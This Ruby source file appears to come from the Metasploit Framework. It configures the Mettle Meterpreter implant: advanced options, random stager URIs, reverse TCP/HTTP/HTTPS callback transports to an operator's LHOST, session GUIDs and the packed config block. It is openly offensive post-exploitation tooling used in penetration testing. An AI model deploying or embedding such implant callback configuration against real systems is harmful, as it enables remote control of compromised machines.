# -*- coding: binary -*-

require 'base64'
require 'metasploit_payloads/mettle'
require 'securerandom'
require 'uri'

module Msf
  module Sessions
    module MettleConfig
      include Msf::Payload::TransportConfig

      def initialize(info = {})
        super

        register_advanced_options(
          [
            OptBool.new(
              'MeterpreterTryToFork',
              'Fork a new process if the functionality is available',
              default: false
            ),
          ]
        )
        unless staged?
          register_advanced_options(
            [
              OptEnum.new(
                'PayloadLinuxMinKernel',
                [true, 'Linux minimum kernel version for compatibility', '2.6', ['2.6', '3.17']]
              )
            ]
          )
        end
      end

      def generate_uri(opts = {})
        ds = opts[:datastore] || datastore
        uri_req_len = ds['StagerURILength'].to_i

        # Choose a random URI length between 30 and 128 bytes
        if uri_req_len == 0
          uri_req_len = 30 + luri.length + rand(127 - (30 + luri.length))
        end

        if uri_req_len < 5
          raise ArgumentError, 'Minimum StagerURILength is 5'
        end

        generate_uri_uuid_mode(:init_connect, uri_req_len, uuid: opts[:uuid])
      end

      def generate_uri_option(opts, opt)
        opts[opt] ? "--#{opt} '#{opts[opt].gsub('\'', "\\'")}' " : ''
      end

      def generate_http_uri(opts)
        if Rex::Socket.is_ipv6?(opts[:lhost])
          target_uri = "#{opts[:scheme]}://[#{opts[:lhost]}]"
        else
          target_uri = "#{opts[:scheme]}://#{opts[:lhost]}"
        end

        target_uri << ':'
        target_uri << opts[:lport].to_s
        target_uri << luri
        target_uri << generate_uri(opts)
        target_uri << '|'
        target_uri << generate_uri_option(opts, :ua)
        target_uri << generate_uri_option(opts, :host)
        target_uri << generate_uri_option(opts, :referer)
        if opts[:cookie]
          opts[:header] = "Cookie: #{opts[:cookie]}"
          target_uri << generate_uri_option(opts, :header)
        end
        target_uri.strip
      end

      def generate_tcp_uri(opts)
        if Rex::Socket.is_ipv6?(opts[:lhost])
          target_uri = "#{opts[:scheme]}://[#{opts[:lhost]}]"
        else
          target_uri = "#{opts[:scheme]}://#{opts[:lhost]}"
        end
        target_uri << ':'
        target_uri << opts[:lport].to_s
        target_uri
      end

      # @param opts [Hash] Payload and transport configuration overrides
      # @return [Hash] Options consumed by the Mettle payload gem
      def generate_config(opts = {})
        opts = opts.dup
        ds = opts[:datastore] || datastore

        opts[:background] = ds['MeterpreterTryToFork'] ? 1 : 0

        if ds['PayloadProcessCommandLine'] != ''
          opts[:name] ||= ds['PayloadProcessCommandLine']
        end

        opts[:uuid] ||= generate_payload_uuid

        unless opts[:transport_config]
          if opts[:inherited_transport]
            opts[:transport_config] = []
          elsif opts[:override_uri]
            transport = URI(opts[:override_uri])
            opts[:transport_config] = [
              {
                scheme: transport.scheme,
                lhost: transport.hostname,
                lport: transport.port,
                uri: transport.path,
                comm_timeout: ds['SessionCommunicationTimeout'].to_i,
                retry_total: ds['SessionRetryTotal'].to_i,
                retry_wait: ds['SessionRetryWait'].to_i
              }
            ]
          elsif opts[:stageless] == true
            case opts[:scheme]
            when 'http'
              opts[:transport_config] = [transport_config_reverse_http(opts)]
            when 'https'
              opts[:transport_config] = [transport_config_reverse_https(opts)]
            when 'tcp'
              opts[:transport_config] = [transport_config_reverse_tcp(opts)]
            else
              raise ArgumentError, "Unknown scheme: #{opts[:scheme]}"
            end
          else
            # Staged payloads inherit the stager's socket.
            opts[:transport_config] = []
          end
        end

        guid = opts[:session_guid]
        guid ||= if opts[:stageless] == true
                   "\x00" * 16
                 else
                   [SecureRandom.uuid.gsub('-', '')].pack('H*')
                 end
        config_opts = {
          ascii_str: true,
          session_guid: guid,
          expiration: (ds[:expiration] || ds['SessionExpirationTimeout']).to_i,
          uuid: opts[:uuid],
          transports: opts[:transport_config],
          extensions: opts[:extensions] || [],
          ext_format: 'bin',
          mettle_platform: opts[:mettle_platform],
          stageless: opts[:stageless] == true
        }.merge(meterpreter_logging_config(opts))
        opts[:config_block] = Rex::Payloads::Meterpreter::Config.new(config_opts).to_b
        if opts[:config_block].length > MetasploitPayloads::Mettle::CONFIG_BLOCK_MAX
          raise ArgumentError, "Mettle config block (#{opts[:config_block].length} bytes) exceeds the #{MetasploitPayloads::Mettle::CONFIG_BLOCK_MAX}-byte embedded slot. " \
            'Drop EXTENSIONS= and `load <ext>` once the session is up.'
        end

        # Preserve the legacy CLI configuration for older Mettle binaries.
        transport = opts[:transport_config].first
        if transport.is_a?(Rex::Post::Meterpreter::GroupTlv)
          opts[:uri] = transport.get_tlv_value(Rex::Post::Meterpreter::TLV_TYPE_C2_URL)
        elsif transport
          case transport[:scheme]
          when 'http', 'https'
            opts[:uri] = opts[:override_uri] || generate_http_uri(transport)
          when 'tcp'
            opts[:uri] = generate_tcp_uri(transport)
          end
        end

        opts[:uuid] = Base64.strict_encode64(opts[:uuid].to_raw)
        opts[:session_guid] = Base64.strict_encode64(guid)
        opts.slice(:uuid, :session_guid, :uri, :debug, :log_file, :name, :background, :config_block).compact
      end

      # Stage encoding is not safe for Mettle (doesn't apply to stageless)
      def encode_stage?
        if datastore['EnableStageEncoding'] && !@warned
          print_warning("Stage encoding is not supported for #{refname}")
          @warned = true
        end

        false
      end
    end
  end
end
